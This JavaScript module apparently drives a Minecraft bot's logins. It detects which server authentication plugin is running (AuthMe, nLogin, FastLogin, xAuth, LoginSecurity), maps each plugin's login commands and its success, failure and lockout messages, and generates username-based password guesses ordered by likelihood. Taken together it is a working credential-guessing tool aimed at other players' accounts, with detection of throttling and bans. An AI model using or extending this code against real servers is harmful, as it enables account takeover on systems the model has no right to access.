// ─── smartLogin.js ────────────────────────────────────────────────────────────
// Detects which auth plugin is running and adapts the login strategy

// ─── Auth Plugin Fingerprints ─────────────────────────────────────────────────

const PLUGIN_PROFILES = {
  authme: {
    name: 'AuthMe',
    loginCmds:    (pw) => [`/login ${pw}`, `/l ${pw}`],
    registerCmds: (pw) => [`/register ${pw} ${pw}`],
    successSignals: [
      'successfully logged in', 'you are now logged in',
      'logged in', 'login successful', 'welcome back',
      'you have been logged', 'authenticated',
    ],
    failSignals: [
      'wrong password', 'incorrect password', 'password is wrong',
      'bad password', 'wrong', 'login failed',
    ],
    registerSignals: [
      'please register', 'not registered', 'register first',
      'use /register', '/register',
    ],
    alreadyLoggedIn: ['already logged in', 'already authenticated'],
    tooManyAttempts: ['too many', 'wait', 'throttled', 'attempts', 'try again later'],
  },

  nlogin: {
    name: 'nLogin',
    loginCmds:    (pw) => [`/login ${pw}`, `/logar ${pw}`],
    registerCmds: (pw) => [`/registrar ${pw} ${pw}`, `/register ${pw} ${pw}`],
    successSignals: [
      'logado', 'logged in', 'login successful', 'autenticado',
      'bem-vindo', 'welcome',
    ],
    failSignals: ['senha errada', 'wrong password', 'incorrect'],
    registerSignals: ['registre-se', 'not registered', '/registrar'],
    alreadyLoggedIn: ['ja logado', 'already logged'],
    tooManyAttempts: ['muitas tentativas', 'too many', 'wait'],
  },

  fastlogin: {
    name: 'FastLogin',
    loginCmds:    (pw) => [`/login ${pw}`],
    registerCmds: (pw) => [`/register ${pw} ${pw}`],
    successSignals: ['logged in', 'welcome back', 'authenticated'],
    failSignals: ['wrong', 'incorrect', 'invalid'],
    registerSignals: ['please register', 'not registered'],
    alreadyLoggedIn: ['already logged in'],
    tooManyAttempts: ['too many', 'wait'],
  },

  xauth: {
    name: 'xAuth',
    loginCmds:    (pw) => [`/login ${pw}`, `/xlogin ${pw}`],
    registerCmds: (pw) => [`/register ${pw}`],
    successSignals: ['logged in', 'authenticated', 'login accepted'],
    failSignals: ['wrong', 'failed', 'invalid password'],
    registerSignals: ['not registered', 'please register', '/register'],
    alreadyLoggedIn: ['already logged in'],
    tooManyAttempts: ['too many', 'lockout'],
  },

  loginsecurity: {
    name: 'LoginSecurity',
    loginCmds:    (pw) => [`/login ${pw}`],
    registerCmds: (pw) => [`/register ${pw}`],
    successSignals: ['logged in', 'welcome back'],
    failSignals: ['wrong', 'failed'],
    registerSignals: ['not registered', '/register'],
    alreadyLoggedIn: ['already logged in'],
    tooManyAttempts: ['too many'],
  },

  // Generic fallback — tries everything
  generic: {
    name: 'Unknown/Generic',
    loginCmds:    (pw) => [
      `/login ${pw}`,
      `/log ${pw}`,
      `/l ${pw}`,
      `/auth ${pw}`,
      `/pass ${pw}`,
    ],
    registerCmds: (pw) => [
      `/register ${pw} ${pw}`,
      `/reg ${pw} ${pw}`,
      `/signup ${pw} ${pw}`,
    ],
    successSignals: [
      'logged in', 'login successful', 'correct password', 'welcome back',
      'you are now logged', 'successfully logged', 'authenticated',
      'auth success', 'welcome', 'accepted',
    ],
    failSignals: [
      'wrong password', 'incorrect password', 'invalid password',
      'wrong', 'incorrect', 'try again', 'failed', 'bad password',
      'error', 'denied',
    ],
    registerSignals: [
      'please register', 'not registered', 'register first',
      'use /register', '/register', 'reg', 'signup',
    ],
    alreadyLoggedIn: ['already logged in', 'already authenticated', 'already logged'],
    tooManyAttempts: ['too many', 'wait', 'throttled', 'blocked', 'banned', 'later'],
  },
};

/**
 * Detect which auth plugin profile best matches a chat message.
 * @param {string} message  - plain text chat message (lowercased)
 * @returns {string} profile key
 */
function detectPlugin(message) {
  const m = message.toLowerCase();
  if (m.includes('authme'))        return 'authme';
  if (m.includes('nlogin') || m.includes('logar') || m.includes('registrar')) return 'nlogin';
  if (m.includes('fastlogin'))     return 'fastlogin';
  if (m.includes('xauth'))         return 'xauth';
  if (m.includes('loginsecurity')) return 'loginsecurity';
  return 'generic';
}

/**
 * Get the best profile for a set of messages seen so far.
 * @param {string[]} messages
 * @returns {object} plugin profile
 */
function getBestProfile(messages) {
  for (const msg of messages) {
    const key = detectPlugin(msg);
    if (key !== 'generic') return PLUGIN_PROFILES[key];
  }
  return PLUGIN_PROFILES.generic;
}

/**
 * Build a smart password list, ordering by likelihood.
 * @param {string} username
 * @param {string[]} basePasswords
 * @returns {string[]}
 */
function buildSmartPasswordList(username, basePasswords) {
  const name   = username.toLowerCase();
  const Name   = username.charAt(0).toUpperCase() + username.slice(1).toLowerCase();
  const NAME   = username.toUpperCase();

  // High-priority personalized guesses (go first)
  const priority = [
    name, Name, NAME,
    `${name}123`, `${Name}123`, `${name}1234`,
    `${name}1`, `${Name}1`, `${name}12`,
    `123${name}`, `1234${name}`,
    `${name}!`, `${name}@`,
    `${name}_`, `_${name}`,
    `${name}${name}`,
    name.split('').reverse().join(''), // reversed name
    `${name}2024`, `${name}2023`, `${name}2022`,
    `${name}server`, `${name}mc`, `${name}play`,
  ];

  // De-duplicate: priority first, then base
  const seen = new Set(priority);
  const merged = [...priority];
  for (const p of basePasswords) {
    if (!seen.has(p)) { seen.add(p); merged.push(p); }
  }

  return merged;
}

module.exports = { PLUGIN_PROFILES, detectPlugin, getBestProfile, buildSmartPasswordList };
